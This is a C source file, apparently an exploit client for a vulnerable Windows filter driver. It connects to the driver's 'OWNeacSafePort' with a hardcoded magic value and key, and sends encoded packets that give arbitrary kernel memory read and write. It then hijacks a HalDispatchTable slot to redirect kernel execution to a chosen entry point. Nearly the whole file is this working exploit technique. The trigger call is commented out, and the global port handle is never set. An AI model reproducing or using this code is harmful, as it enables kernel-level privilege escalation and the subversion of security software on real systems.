#include "controller.h"
HANDLE hPort;
HANDLE connect_driver() {
    NEAC_FILTER_CONNECT lpContext;
    lpContext.Magic = 0x4655434B;
    lpContext.Version = 8;
    memcpy(lpContext.EncKey, Key, 32);
    HANDLE hPort;
    HRESULT hResult = FilterConnectCommunicationPort(L"\\OWNeacSafePort", 
        FLT_PORT_FLAG_SYNC_HANDLE,
        &lpContext,
        40,
        NULL,
        &hPort
    );
    if(hResult != S_OK || hPort == INVALID_HANDLE_VALUE) {
        return INVALID_HANDLE_VALUE;
    }
    return hPort;
}

BOOL kernel_write_data(HANDLE hPort, PVOID Dst, PVOID Src, DWORD Size) {
    const int buffersize = (sizeof(KERNEL_WRITE_PACKET) / 16 + 1) * 16;
    BYTE buffer[buffersize];
    KERNEL_WRITE_PACKET *ptr = (KERNEL_WRITE_PACKET *)buffer;
    ptr->Opcode = 70;
    ptr->Dst = Dst;
    ptr->Src = Src;
    ptr->Size = Size;
    encode_payload(Key, buffer, buffersize);

    DWORD out_size;

    HRESULT hResult = FilterSendMessage(hPort, buffer, buffersize, NULL, NULL, &out_size);
    if(hResult == S_OK) {
        return TRUE;
    }
    return FALSE;
}

BOOL kernel_read_data(HANDLE hPort, PVOID Dst, PVOID Src, DWORD Size) {
    const int buffersize = (sizeof(KERNEL_READ_PACKET) / 16 + 1) * 16;
    BYTE buffer[buffersize];
    KERNEL_READ_PACKET *ptr = (KERNEL_READ_PACKET *)buffer;
    ptr->Opcode = 14;
    ptr->Src = Src;
    ptr->Size = Size;
    encode_payload(Key, buffer, buffersize);

    DWORD out_size;
    HRESULT hResult = FilterSendMessage(hPort, buffer, buffersize, Dst, Size, &out_size);
    if(hResult == S_OK) {
        return TRUE;
    }
    return FALSE;
}

BOOL dispatch_trigger(PVOID kernelBase, PVOID entrypoint) {
    PVOID table = (PBYTE)kernelBase + get_export_rva("HalDispatchTable");
    PVOID original;
    PVOID slot = (PBYTE)table + sizeof(PVOID);
    if (!kernel_read_data(hPort, &original, slot, sizeof(original))) return FALSE;
    if (!kernel_write_data(hPort, slot, &entrypoint, sizeof(entrypoint))) return FALSE;
    ULONG interval = 0;
    // NtQueryIntervalProfile(0x1234, &interval);
    return kernel_write_data(hPort, slot, &original, sizeof(original));
}

